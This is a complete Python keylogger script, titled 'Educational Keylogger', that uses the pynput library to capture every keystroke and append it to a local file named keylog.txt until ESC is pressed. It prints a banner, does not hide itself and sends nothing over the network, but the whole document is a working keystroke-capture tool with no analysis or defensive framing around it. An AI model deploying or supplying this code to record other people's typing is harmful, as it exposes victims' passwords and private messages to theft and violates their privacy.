from pynput import keyboard

log_file = "keylog.txt"

def write_to_file(text):
    with open(log_file, "a", encoding="utf-8") as f:
        f.write(text)
        f.flush()

def on_press(key):
    try:
        write_to_file(key.char)
    except AttributeError:
        write_to_file(f"[{key.name}]")

def on_release(key):
    if key == keyboard.Key.esc:
        print("\nKeylogger stopped.")
        return False

def main():
    print("=== Educational Keylogger ===")
    print("Press ESC to stop...\n")

    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()

if __name__ == "__main__":
    main()